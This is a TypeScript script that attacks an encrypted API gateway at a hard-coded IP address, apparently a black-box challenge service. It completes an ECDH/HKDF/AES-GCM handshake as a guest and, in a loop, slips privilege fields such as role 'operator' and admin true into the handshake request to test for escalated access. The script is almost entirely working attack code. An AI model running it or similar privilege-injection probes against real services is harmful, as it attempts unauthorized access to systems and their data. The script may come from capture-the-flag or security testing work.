const BASE = "http://20.207.193.56:8080";
const EC = { name: "ECDH", namedCurve: "P-256" };
const te = new TextEncoder();
const b64 = (b: Uint8Array) => Buffer.from(b).toString("base64");
const ub = (s: string) => new Uint8Array(Buffer.from(s, "base64"));
function CJ(o: any): string { const k = Object.keys(o).sort(); let p: string[] = []; for (const x of k) { const v = o[x]; p.push(JSON.stringify(x) + ":" + (typeof v === "object" && v !== null && !Array.isArray(v) ? CJ(v) : JSON.stringify(v))); } return "{" + p.join(",") + "}"; }
async function post(path: string, body: any) {
  const r = await fetch(BASE + path, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
  const t = await r.text();
  try { return { status: r.status, j: JSON.parse(t) }; } catch { return { status: r.status, raw: t.slice(0, 300) }; }
}
async function attempt(extra: any) {
  const s = await post("/api/session", {});
  const kp = await crypto.subtle.generateKey(EC, true, ["deriveBits"]);
  const raw = await crypto.subtle.exportKey("raw", kp.publicKey);
  const hs: any = await post("/api/transport/handshake", { guest_token: s.j.guest_token, client_pub: b64(new Uint8Array(raw)), ...extra });
  if (!hs.j || !hs.j.server_pub) return JSON.stringify(hs).slice(0, 150);
  const sp = await crypto.subtle.importKey("raw", ub(hs.j.server_pub), EC, false, []);
  const bits = await crypto.subtle.deriveBits({ name: "ECDH", public: sp }, kp.privateKey, 256);
  const ikm = await crypto.subtle.importKey("raw", bits, "HKDF", false, ["deriveBits"]);
  const kb = await crypto.subtle.deriveBits({ name: "HKDF", hash: "SHA-256", salt: ub(hs.j.salt), info: te.encode("blackbox:gw:v1") }, ikm, 256);
  const key = await crypto.subtle.importKey("raw", kb, "AES-GCM", false, ["encrypt", "decrypt"]);
  const sid = hs.j.sid; const seq = 1; const iv = crypto.getRandomValues(new Uint8Array(12));
  const pt = te.encode(CJ({ op: "status", args: {} }));
  const aad = te.encode(CJ({ seq, sid, v: 1 }));
  const ct = new Uint8Array(await crypto.subtle.encrypt({ name: "AES-GCM", iv, additionalData: aad }, key, pt));
  const r = await fetch(BASE + "/api/gateway", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ sid, seq, iv: b64(iv), ct: b64(ct.slice(0, -16)), tag: b64(ct.slice(-16)) }) });
  const out: any = await r.json();
  if (!out.ct) return JSON.stringify(out).slice(0, 150);
  const buf = new Uint8Array([...ub(out.ct), ...ub(out.tag)]);
  const dec = await crypto.subtle.decrypt({ name: "AES-GCM", iv: ub(out.iv), additionalData: te.encode(CJ({ seq: out.seq, sid, v: 1 })) }, key, buf);
  return new TextDecoder().decode(dec);
}
for (const extra of [{role:"operator"},{operator:true},{as:"operator"},{scope:"operator"},{typ:"operator"},{role:"admin"},{admin:true}]) {
  console.log(JSON.stringify(extra), "=>", (await attempt(extra)).slice(0, 200));
}
